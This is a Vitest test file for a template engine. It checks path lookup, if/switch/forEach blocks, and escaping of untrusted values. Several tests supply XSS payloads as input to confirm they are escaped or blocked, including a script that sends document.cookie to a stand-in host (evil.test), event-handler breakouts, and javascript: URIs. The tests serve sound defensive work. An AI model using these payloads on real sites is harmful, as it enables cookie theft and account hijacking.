import { describe, expect, it } from "vitest";
import renderEngine, { renderDynamicTemplate } from "./engine";
import markdownToHTML from "./markdown";

describe("Dynamic Template Engine", () => {
  // 1. Simple path resolution + raysite prefix + case-insensitive fallback
  it("1. resolves colon paths, strips raysite root prefix, and matches keys case-insensitively", () => {
    const template = `Theme: {{raysite:theme}} | Title: {{raysite : page : title}} | Body: {{Content:HTML}}`;
    const data = {
      theme: "light",
      page: { title: "Docs" },
      content: { html: "Welcome" },
    };

    const result = renderDynamicTemplate(template, data);

    // Expected output:
    // "Theme: light | Title: Docs | Body: Welcome"
    expect(result).toBe("Theme: light | Title: Docs | Body: Welcome");
  });

  // 2. XSS attempt: script tag injection in expression
  it("2. escapes <script> XSS payloads in expressions by default", () => {
    const result = renderEngine({
      template: `<p>Comment: {{comment:body}}</p>`,
      comment: { body: `<script>fetch("https://evil.test?c=" + document.cookie)</script>` },
    });

    // Expected output:
    // '<p>Comment: &lt;script&gt;fetch(&quot;https://evil.test?c=&quot; + document.cookie)&lt;/script&gt;</p>'
    expect(result).toBe(
      '<p>Comment: &lt;script&gt;fetch(&quot;https://evil.test?c=&quot; + document.cookie)&lt;/script&gt;</p>'
    );
  });

  // 3. XSS attempt: HTML attribute breakout via quotes and event handlers
  it("3. escapes quotes and event handlers to block HTML attribute breakout XSS", () => {
    const result = renderEngine({
      template: `<input value="{{user:input}}" />`,
      user: { input: `" autofocus onfocus="alert('xss')` },
    });

    // Expected output:
    // '<input value="&quot; autofocus onfocus=&quot;alert(&#39;xss&#39;)" />'
    expect(result).toBe(
      '<input value="&quot; autofocus onfocus=&quot;alert(&#39;xss&#39;)" />'
    );
  });

  // 4. XSS attempt: javascript: / data:text/html URI payload
  it("4. neutralizes dangerous javascript: and data:text/html URI payloads", () => {
    const result = renderEngine({
      template: `<a href="{{link:url}}">Go</a> <iframe src="{{frame:src}}"></iframe>`,
      link: { url: "javascript:alert(1)" },
      frame: { src: "  DATA:TEXT/HTML,<script>alert(2)</script>" },
    });

    // Expected output:
    // '<a href="#blocked">Go</a> <iframe src="#blocked"></iframe>'
    expect(result).toBe('<a href="#blocked">Go</a> <iframe src="#blocked"></iframe>');
  });

  // 5. XSS attempt: fallback value containing XSS payload
  it("5. escapes XSS payloads when {{#fallback}} outputs a non-empty value", () => {
    const result = renderEngine({
      template: `<div>{{#fallback (user:nickname)}}Guest{{#end}}</div>`,
      user: { nickname: `<img src=x onerror=alert(1)>` },
    });

    // Expected output:
    // '<div>&lt;img src=x onerror=alert(1)&gt;</div>'
    expect(result).toBe("<div>&lt;img src=x onerror=alert(1)&gt;</div>");
  });

  // 6. Explicit :raw modifier for trusted HTML
  it("6. preserves raw markup when :raw suffix is explicitly specified", () => {
    const result = renderEngine({
      template: `<article>{{article:safeHtml:raw}}</article>`,
      article: { safeHtml: "<b>Bold</b> <i>Italic</i>" },
    });

    // Expected output:
    // "<article><b>Bold</b> <i>Italic</i></article>"
    expect(result).toBe("<article><b>Bold</b> <i>Italic</i></article>");
  });

  it("allows all interpolations to render as HTML when allowHtml is enabled", () => {
    const result = renderEngine(
      {
        template: `<article>{{article:safeHtml}} {{article:text}}</article>`,
        article: { safeHtml: "<b>Bold</b>", text: "Trusted & safe" },
      },
      { allowHtml: true },
    );

    expect(result).toBe("<article><b>Bold</b> Trusted & safe</article>");
  });

  it("renders Markdown-generated HTML in the page content slot", () => {
    const content = markdownToHTML("Welcome to my Blog!")[`html`];
    const result = renderEngine({
      template: `<main>{{raysite:content:html:raw}}</main>`,
      raysite: { content: { html: content } },
    });

    expect(result).toBe("<main><p>Welcome to my Blog!</p>\n</main>");
  });

  // 7. #if / #elseIf / #else branching
  it("7. evaluates #if, #elseIf, and #else branches in order", () => {
    const template =
      `{{#if (flags:isAdmin)}}Admin{{#elseIf (flags:isEditor)}}Editor{{#else}}Viewer{{#end}}`;

    const r1 = renderDynamicTemplate(template, { flags: { isAdmin: false, isEditor: true } });
    const r2 = renderDynamicTemplate(template, { flags: { isAdmin: false, isEditor: false } });

    // Expected outputs:
    // r1 -> "Editor"
    // r2 -> "Viewer"
    expect(r1).toBe("Editor");
    expect(r2).toBe("Viewer");
  });

  // 8. #forEach loop with scoped alias and safe escaping per item
  it("8. iterates over arrays with #forEach, scopes loop alias, and escapes item fields", () => {
    const result = renderEngine({
      template: `{{#forEach (items) as (item)}}[{{item:name}}:{{item:idea}}] {{#end}}`,
      items: [
        { name: "A", idea: "Fast CLI" },
        { name: "B", idea: "<svg onload=alert(1)>" },
      ],
    });

    // Expected output:
    // "[A:Fast CLI] [B:&lt;svg onload=alert(1)&gt;] "
    expect(result).toBe("[A:Fast CLI] [B:&lt;svg onload=alert(1)&gt;] ");
  });

  // 9. #switch / #case / #default matching
  it("9. matches #switch cases and falls back to #default when unmatched", () => {
    const template =
      `{{#switch (code) case (1)}}One{{#case (2)}}Two{{#default}}Other{{#end}}`;

    const r1 = renderDynamicTemplate(template, { code: 1 });
    const r2 = renderDynamicTemplate(template, { code: "2" });
    const r3 = renderDynamicTemplate(template, { code: 99 });

    // Expected outputs:
    // r1 -> "One"
    // r2 -> "Two"
    // r3 -> "Other"
    expect(r1).toBe("One");
    expect(r2).toBe("Two");
    expect(r3).toBe("Other");
  });

  // 10. Rejects nested interpolation {{a:{{b}}}} and prototype keys
  it("10. throws on nested interpolation {{a:{{b}}}} and blocks prototype properties", () => {
    expect(() =>
      renderDynamicTemplate("{{a:{{b}}}}", { a: { x: 1 }, b: "x" })
    ).toThrow("Nested interpolation is not allowed");

    const protoCheck = renderDynamicTemplate("Proto:{{user:constructor}}|{{user:toString}}", {
      user: { name: "Sam" },
    });

    // Expected output:
    // "Proto:|"
    expect(protoCheck).toBe("Proto:|");
  });
});